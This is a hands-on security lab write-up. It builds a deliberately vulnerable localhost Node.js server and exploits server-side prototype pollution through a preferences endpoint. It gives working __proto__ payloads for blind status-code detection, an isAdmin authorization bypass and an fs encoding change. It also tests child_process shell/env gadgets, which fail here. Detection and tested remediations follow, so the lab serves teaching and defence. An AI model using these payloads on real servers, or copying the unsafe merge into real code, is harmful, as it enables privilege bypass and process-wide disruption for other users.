# Lab: Prototype Pollution Server Side

Pollute `Object.prototype` inside a running Node.js server through a preferences endpoint, detect it blind through the HTTP status code, then convert it into an authorisation bypass and a change in how a core `fs` API behaves.

> [!warning] Authorized use only
> Run this only against the disposable target written below, on an isolated host, bound to
> `127.0.0.1`. Server-side prototype pollution changes global state for **every** request the
> process handles, not just yours — running it against a shared or production system is a denial of
> service against other users even when you intended only to probe.

**Module:** Client-Side Attacks / Prototype Pollution · **Target:** self-hosted Node.js server (`app.js`, written below) · **Difficulty:** Advanced · **Time:** ~60 min · **OWASP:** A03:2021

---

## Objective

Prove the server-side variant of prototype pollution end to end and be able to explain why it is a different vulnerability from the client-side one despite sharing a mechanism. By the end you will have:

1. Polluted `Object.prototype` in a live Node process through a JSON body.
2. Detected the pollution **blind**, using only the HTTP status code of an unrelated response.
3. Confirmed it a second way, through a change in response *shape* rather than content.
4. Escalated to an **authorisation bypass** — reached an admin endpoint that returned `403` moments earlier.
5. Reached into a Node core API (`fs.readFileSync`) and changed the encoding of a file the application exports.
6. Observed the pollution leaking into unrelated objects through `for...in`, which is the collateral damage that makes this a stability problem as well as a security one.
7. Tested three remediations and recorded which one actually stopped the attack.

The difference from [[Lab-Prototype-Pollution-to-XSS]] is not the payload. It is that here the polluted realm is **shared between users and persists until the process restarts**, and there is a server-side log entry to find.

## Prerequisites

Knowledge:

- The mechanism itself — read [[Prototype-Pollution]] and [[Server-Side-Prototype-Pollution]] first.
- Why `JSON.parse` produces `__proto__` as a genuine own key, covered in step 1 of [[Lab-Prototype-Pollution-to-XSS]].
- The difference between an own property and an inherited one, and what `for...in` iterates.

Tooling:

- Node.js. **Every result below was captured on Node v24.18.0**, and that version matters more than usual — see the warning in step 5.
- `curl`. Nothing else; the target is dependency-free, so there is no `npm install` and nothing to audit but the file you write.

## Environment Setup

### 1. Check the port

```bash
ss -ltn | grep ':4000' || echo 'port 4000 free'
```

### 2. Write the target

```bash
mkdir -p ~/labs/sspp/data && cd ~/labs/sspp
printf 'quarterly notes: nothing secret here\n' > data/notes.txt
printf 'DB_PASSWORD=hunter2\nAPI_KEY=sk-live-9f83\n' > data/.env
```

Save as `app.js`:

```javascript
const http = require('http');
const fs   = require('fs');
const path = require('path');

// ---- in-memory "database" ------------------------------------------------
const users = {
  carlos: { name: 'carlos', plan: 'free', prefs: { theme: 'light' } }
};

// ---- SINK: recursive merge, no key filtering, walks into __proto__ -------
function merge(target, source) {
  for (const key in source) {
    if (typeof source[key] === 'object' && source[key] !== null) {
      if (typeof target[key] !== 'object' || target[key] === null) target[key] = {};
      merge(target[key], source[key]);
    } else {
      target[key] = source[key];
    }
  }
  return target;
}

function body(req) {
  return new Promise(r => { let d = ''; req.on('data', c => d += c); req.on('end', () => r(d)); });
}

function send(res, obj, opts) {
  opts = opts || {};
  // GADGET 1 — status is never set by this application, so it is inheritable.
  res.writeHead(opts.status || 200, { 'Content-Type': 'application/json' });
  res.end(JSON.stringify(obj, null, opts.jsonSpaces || 0));
}

const server = http.createServer(async (req, res) => {
  const u = new URL(req.url, 'http://127.0.0.1');

  if (req.method === 'POST' && u.pathname === '/api/prefs') {
    let input;
    try { input = JSON.parse(await body(req)); }
    catch (e) { return send(res, { error: 'bad json' }, { status: 400 }); }
    merge(users.carlos.prefs, input);                    // SOURCE -> SINK
    return send(res, { ok: true, prefs: users.carlos.prefs }, {});
  }

  if (req.method === 'GET' && u.pathname === '/api/prefs') {
    return send(res, { prefs: users.carlos.prefs }, {});
  }

  if (req.method === 'GET' && u.pathname === '/api/admin/users') {
    const session = { user: 'carlos' };                  // plain object, no isAdmin key
    // GADGET 2 — authorization decision reads a property the app never sets.
    if (!session.isAdmin) return send(res, { error: 'forbidden' }, { status: 403 });
    return send(res, { users: Object.keys(users), secret: 'flag{sspp-authz-bypass}' }, {});
  }

  if (req.method === 'GET' && u.pathname === '/api/export') {
    const name = path.basename(u.searchParams.get('file') || 'notes.txt');
    const file = path.join(__dirname, 'data', name);
    let data;
    // GADGET 3 — fs options object is a plain {}; encoding is inheritable.
    try { data = fs.readFileSync(file, {}); }
    catch (e) { return send(res, { error: 'no such file' }, { status: 404 }); }
    return send(res, { file: name, content: data.toString() }, {});
  }

  return send(res, { error: 'not found' }, { status: 404 });
});

server.listen(4000, '127.0.0.1', () => console.log('listening on http://127.0.0.1:4000/'));
```

### 3. Start it and take the baseline

```bash
node app.js &
```

```bash
curl -s http://127.0.0.1:4000/api/prefs; echo
curl -s -i http://127.0.0.1:4000/api/admin/users | head -1
curl -s 'http://127.0.0.1:4000/api/export?file=notes.txt'
```

```text
{"prefs":{"theme":"light"}}
HTTP/1.1 403 Forbidden
{"file":"notes.txt","content":"quarterly notes: nothing secret here\n"}
```

Three facts to hold onto: prefs contains one key, the admin route is forbidden, and the export route returns plain text.

---

## Walkthrough

> [!important] Restart between experiments
> Pollution persists for the life of the process. Every step below assumes a **freshly started**
> server, and results will be confusing if you skip that — a leftover `isAdmin` from an earlier run
> makes step 4 look like it succeeded before you sent anything.

### Step 1 — Blind detection through the status code

You will rarely have the source. What you always have is a response you can compare against itself. `send()` reads `opts.status` and the application never sets it, so an inherited value wins:

```http
POST /api/prefs HTTP/1.1
Host: 127.0.0.1:4000
Content-Type: application/json
Content-Length: 28

{"__proto__":{"status":418}}
```

Then ask for something completely unrelated:

```bash
curl -s -i http://127.0.0.1:4000/api/prefs | head -1
```

```text
HTTP/1.1 418 I'm a Teapot
```

A `GET` to a route you did not touch now answers `418`. Nothing in the request said so. That single observation is a confirmed server-side prototype pollution — and it required no source access, no error message and no timing analysis.

`418` is a good probe value precisely because no framework produces it by accident. Other status-shaped properties worth trying on real targets are `status`, `statusCode`, `code` and `httpStatus`; which one is live depends on the framework.

### Step 2 — A second, independent confirmation

One oracle can be a coincidence. Confirm through a different observable — the *shape* of the response rather than its status. `JSON.stringify(obj, null, opts.jsonSpaces || 0)` reads another never-set property:

```http
POST /api/prefs HTTP/1.1
Host: 127.0.0.1:4000
Content-Type: application/json

{"__proto__":{"jsonSpaces":4}}
```

```bash
curl -s http://127.0.0.1:4000/api/prefs
```

```text
{
    "prefs": {
        "theme": "light",
        "status": 418
    }
}
```

Two things happened, and the second is more interesting than the first.

The indentation changed, confirming the pollution independently. But `"status": 418` is now an **own property of the prefs object**, which `JSON.stringify` would not otherwise serialise. It got there because `merge()` iterates with `for...in`, and `for...in` walks inherited enumerable properties too. Once `Object.prototype` carries `status`, every subsequent merge copies it onto its target as a real own property.

That is the collateral damage that makes server-side pollution an availability problem as well as a confidentiality one: every `for...in` in the process — in your code, in your dependencies, in the framework — starts seeing keys nobody put there. Validation loops gain fields. Serialisers emit them. ORMs try to persist them.

### Step 3 — Restart, and prove the authorisation gadget

```bash
pkill -f 'node app.js'; node app.js &
curl -s -i http://127.0.0.1:4000/api/admin/users | head -1
curl -s http://127.0.0.1:4000/api/admin/users; echo
```

```text
HTTP/1.1 403 Forbidden
{"error":"forbidden"}
```

Now pollute the property the authorisation check reads:

```http
POST /api/prefs HTTP/1.1
Host: 127.0.0.1:4000
Content-Type: application/json

{"__proto__":{"isAdmin":true}}
```

```text
{"ok":true,"prefs":{"theme":"light"}}
```

Note that the response to the attack is entirely unremarkable — `prefs` is unchanged, `ok: true`. Nothing indicates that anything happened. Then:

```bash
curl -s -i http://127.0.0.1:4000/api/admin/users | head -1
curl -s http://127.0.0.1:4000/api/admin/users; echo
```

```text
HTTP/1.1 200 OK
{"users":["carlos"],"secret":"flag{sspp-authz-bypass}"}
```

The gadget is worth staring at:

```javascript
const session = { user: 'carlos' };   // the app never writes isAdmin
if (!session.isAdmin) return ...403;
```

This is not exotic code. It is the ordinary shape of a permission check on a plain object, and it is exploitable for exactly the reason a client-side gadget is: **optionality**. A property the application always sets would be shadowed by its own value and the inherited one would never be read. The check is safe only by accident of assignment order.

Crucially, this now applies to **every user of the process**, and it persists until restart. That is the whole difference from the client-side variant, where the polluted realm dies with the tab.

### Step 4 — Reach into a Node core API

Application logic is not the boundary. `fs.readFileSync(file, {})` passes a plain object as its options, and Node reads `options.encoding` off it:

```bash
curl -s 'http://127.0.0.1:4000/api/export?file=.env'
```

```text
{"file":".env","content":"DB_PASSWORD=hunter2\nAPI_KEY=sk-live-9f83\n"}
```

```http
POST /api/prefs HTTP/1.1
Host: 127.0.0.1:4000
Content-Type: application/json

{"__proto__":{"encoding":"base64"}}
```

```bash
curl -s 'http://127.0.0.1:4000/api/export?file=.env'
```

```text
{"file":".env","content":"REJfUEFTU1dPUkQ9aHVudGVyMgpBUElfS0VZPXNrLWxpdmUtOWY4Mwo="}
```

The file contents are now base64. On its own that is a curiosity — but it proves reach into a Node core API from an HTTP body, which is the precondition for every serious server-side gadget. In a target where the same options object controls `flag`, `mode` or `withFileTypes`, the same reach becomes a write primitive or an information leak.

### Step 5 — Test the classic RCE gadgets, and record the result honestly

The canonical server-side escalation in the literature is polluting `child_process` options — `shell`, `env`, `NODE_OPTIONS` — so that an `execFile`/`spawn` call with a hard-coded, argument-safe invocation is rerouted through a shell. Test it rather than assuming it:

```bash
node -e '
const cp = require("child_process");
Object.prototype.shell = "/bin/sh";
const r = cp.spawnSync("/bin/echo", ["hello; id"], {});
console.log("spawnSync stdout:", JSON.stringify(String(r.stdout)));
'
node -e '
const cp = require("child_process");
Object.prototype.env = { EVIL: "yes", PATH: process.env.PATH };
const r = cp.spawnSync("/usr/bin/env", [], {});
console.log(String(r.stdout).split("\n").filter(l => l.startsWith("EVIL")));
'
```

```text
spawnSync stdout: "hello; id\n"
[]
```

Both failed. `hello; id` was echoed literally rather than interpreted by a shell, and the polluted `env` was not adopted.

> [!important] Version-dependent result
> These two gadgets did **not** fire on **Node v24.18.0** on this host. Do not read that as "Node is
> immune" and do not read it as a claim about any particular version boundary — it is one measured
> data point on one runtime. Node has repeatedly hardened option handling in `child_process`, and
> the correct professional move is to **run this exact probe against the target's own Node version**
> before reporting either that RCE is reachable or that it is not. State the version in your
> finding.

The `fs` `encoding` gadget in step 4 *did* fire on the same runtime, which is the useful lesson: gadget availability is per-API and per-version, and a negative result on one API says nothing about another.

### Step 6 — Recognise the source pattern

Any of these is a source when the value comes from a request:

```javascript
merge(defaults, req.body);                       // this lab
Object.assign({}, defaults, req.body);           // safe for __proto__, unsafe for constructor chains in some libs
lodash.merge(config, req.body);                  // historically the canonical vulnerable helper
setByPath(obj, req.query.path, req.query.value); // path-setter: "a.b.c" -> obj.a.b.c
qs.parse('a[__proto__][x]=1');                   // query-string-to-object
```

Trace them with the discipline in [[Source-to-Sink-Taint-Tracing]] and the Node-specific sink list in [[Node-JS-Sink-Taxonomy]].

---

## Expected Result

> [!success] Proof of exploitation
> Posting `{"__proto__":{"status":418}}` to `/api/prefs` caused an unrelated `GET /api/prefs` to
> answer **`HTTP/1.1 418 I'm a Teapot`**. Posting `{"__proto__":{"isAdmin":true}}` turned
> `GET /api/admin/users` from **`403 Forbidden`** into **`200 OK`** returning
> `flag{sspp-authz-bypass}`, with no change visible in the response to the polluting request itself.
> Posting `{"__proto__":{"encoding":"base64"}}` changed `/api/export?file=.env` from plaintext to
> `REJfUEFTU1dPUkQ9aHVudGVyMgpBUElfS0VZPXNrLWxpdmUtOWY4Mwo=`, proving the pollution reaches a Node
> core API. All three effects persisted for the life of the process and applied to every client.

## Detection

Unlike the client-side variant — where the payload never leaves the browser — this attack **is** in the request, which makes it genuinely detectable.

| Source | Signal |
| --- | --- |
| Reverse proxy / WAF request log | Request bodies or query strings containing `__proto__`, `constructor`, or `prototype` as a JSON key or bracket segment. Highest-value single rule. |
| Application access log | A route's status code changing globally right after a write to an unrelated endpoint — the step 1 oracle looks identical from the defender's side. |
| Application access log | `403`→`200` transitions on a privileged route for a session that never changed role. |
| Error/APM telemetry | A burst of `TypeError` and schema-validation failures across unrelated endpoints, caused by `for...in` loops suddenly seeing extra keys (step 2). |
| Process metrics | Behaviour that resets exactly at deploy or restart — the strongest circumstantial evidence that global state was poisoned. |

Two caveats to keep the claim honest. First, `__proto__` in a JSON body is trivially obfuscated in some parsers (`constructor.prototype`, nested bracket notation from a query-string parser, or a `%5f%5fproto%5f%5f`-style encoding depending on where the decoding happens), so a literal string match is a starting point and not a control. Second, the *effect* of the pollution — steps 3 and 4 — produces requests that are individually completely normal; only the correlation with the earlier write is suspicious.

A cheap and very effective runtime canary, worth deploying regardless of whether you can find the merge:

```javascript
// Register a getter for a property name the application never uses.
// If anything ever reads it, something has polluted the prototype.
Object.defineProperty(Object.prototype, '__pollution_canary__', {
  get() { require('./alerting').fire('prototype pollution canary read'); return undefined; },
  configurable: true
});
```

## Remediation

Three controls were tested against the exact payloads above.

**1. Filter keys and iterate own properties only.** The fix that belongs in the merge:

```javascript
function safeMerge(target, source) {
  for (const key of Object.keys(source)) {                 // own enumerable keys only
    if (key === '__proto__' || key === 'constructor' || key === 'prototype') continue;
    if (typeof source[key] === 'object' && source[key] !== null) {
      if (typeof target[key] !== 'object' || target[key] === null) target[key] = Object.create(null);
      safeMerge(target[key], source[key]);
    } else {
      target[key] = source[key];
    }
  }
  return target;
}
```

```text
merged: {"theme":"dark"} ({}).isAdmin = undefined
```

The legitimate `theme` preference still applies; the pollution does not. Both halves are load-bearing — `Object.keys` alone is insufficient because `__proto__` *is* an own key of the parsed body, and the deny-list alone is insufficient against `constructor.prototype` chains.

**2. Freeze the prototype at startup.** A blunt, whole-process backstop that requires no change to the merge:

```javascript
'use strict';
Object.freeze(Object.prototype);   // first statement of the entry module
```

```text
blocked: TypeError: Cannot add property isAdmin, object is not extensible
({}).isAdmin = undefined
```

Under `'use strict'` the write **throws**, which is better than silent failure because it becomes an alertable event. Test thoroughly first: some libraries legitimately extend built-in prototypes at load time and will break loudly.

**3. Run Node with `--disable-proto=throw`.**

```bash
node --disable-proto=throw app.js
```

```text
blocked: Error: Accessing Object.prototype.__proto__ has been disallowed with --disable-proto=throw
({}).isAdmin = undefined
```

Understand precisely what this does, because it is easy to over-read. It removes the `Object.prototype.__proto__` **accessor**. The parsed JSON body still contains `__proto__` as an own data property — reading `body.__proto__` returns the attacker's object quite happily. What throws is the merge's read of `target.__proto__`, where `target` is an ordinary object that inherits the (now-removed) accessor. That is enough to break this chain, but it is a runtime flag, not a validation strategy.

Beyond those three:

- **Use `Object.create(null)` or `Map`** for any dictionary keyed by user-controlled strings. A null-prototype object has no prototype to pollute and nothing to inherit.
- **Fix the gadget as well as the source.** `session.isAdmin` should be an explicitly assigned own property (`{ user, isAdmin: false }`), so an inherited value can never win. This is the change that survives the next vulnerable merge.
- **Validate request bodies against a schema** that rejects unknown keys outright, rather than merging whatever arrives.
- **Prefer well-maintained merge helpers** and keep them patched; several popular ones have carried this exact bug.

The tempting-but-wrong fix is a WAF rule blocking the literal string `__proto__`. It stops the payload in this lab and none of the encodings, nested forms, or `constructor.prototype` variants.

## Cleanup

```bash
pkill -f 'node app.js'
rm -rf ~/labs/sspp
```

There is no database to reset and no container to remove: the polluted realm is the Node process, and killing it destroys it completely. That property is worth noticing — it is also why a real incident response to this bug starts with "restart the process", and why "it went away after the deploy" is a symptom rather than a fix.

## Troubleshooting

| Symptom | Cause | Fix |
| --- | --- | --- |
| `EADDRINUSE` on start | Port 4000 taken. | `ss -ltn \| grep 4000`, change the port in `app.js` and in every URL. |
| The admin route returns `200` before you polluted anything | The process still carries pollution from a previous run. | `pkill -f 'node app.js'` and start again. Do this between every experiment. |
| `{"error":"bad json"}` | The shell mangled the quoting. | Put the body in a file and use `curl -d @body.json`, or use single quotes around the whole JSON. |
| Status oracle does not fire | The payload reached `merge` but `send()` was called with an explicit `status`. | Probe a route that succeeds (`GET /api/prefs`), not one that already sets a status. |
| `encoding` gadget has no effect | Your Node version reads `fs` options differently. | Re-run the standalone probe in step 4 with `node -e`; record the version and report what you measured. |
| Everything works, then stops after a few minutes | Something restarted the process (nodemon, a supervisor). | Run it in the foreground so you can see the restart. |

## References

- PortSwigger Research — Server-side prototype pollution: black-box detection without the DoS: <https://portswigger.net/research/server-side-prototype-pollution>
- PortSwigger Web Security Academy — Prototype pollution: <https://portswigger.net/web-security/prototype-pollution>
- Node.js CLI documentation — `--disable-proto`: <https://nodejs.org/api/cli.html>
- Node.js `fs` documentation — options objects and `encoding`: <https://nodejs.org/api/fs.html>
- MDN — `Object.prototype.__proto__`: <https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Global_Objects/Object/proto>
- MDN — `for...in` and inherited enumerable properties: <https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Statements/for...in>
- CWE-1321: Improperly Controlled Modification of Object Prototype Attributes: <https://cwe.mitre.org/data/definitions/1321.html>
- OWASP Top 10 2021 — A03:2021 Injection: <https://owasp.org/Top10/A03_2021-Injection/>

## Related

- [[Server-Side-Prototype-Pollution]] — the technique note this lab drills, with the full blind-detection catalogue.
- [[Prototype-Pollution]] — the underlying mechanism and the `constructor.prototype` variant the deny-list must also cover.
- [[Prototype-Pollution-Gadgets]] — the taxonomy of optional-property reads that turn an inert write into impact.
- [[Lab-Prototype-Pollution-to-XSS]] — the client-side sibling, where the realm dies with the tab and nothing reaches a log.
- [[Node-JS-Sink-Taxonomy]] — the Node sinks a server-side gadget can terminate in.
- [[Source-to-Sink-Taint-Tracing]] — the review discipline for finding the merge before an attacker does.
- [[Access-Control-Vulnerabilities-in-Web-Applications]] — the class the `isAdmin` gadget lands in once you write it up.
- [[Injection-Hunt-Project]] — the capstone that hunts this class across a whole application rather than one endpoint.
- [[Practical-Labs/Lab-Template|Lab Template]] — the shared structure every lab in this folder follows.
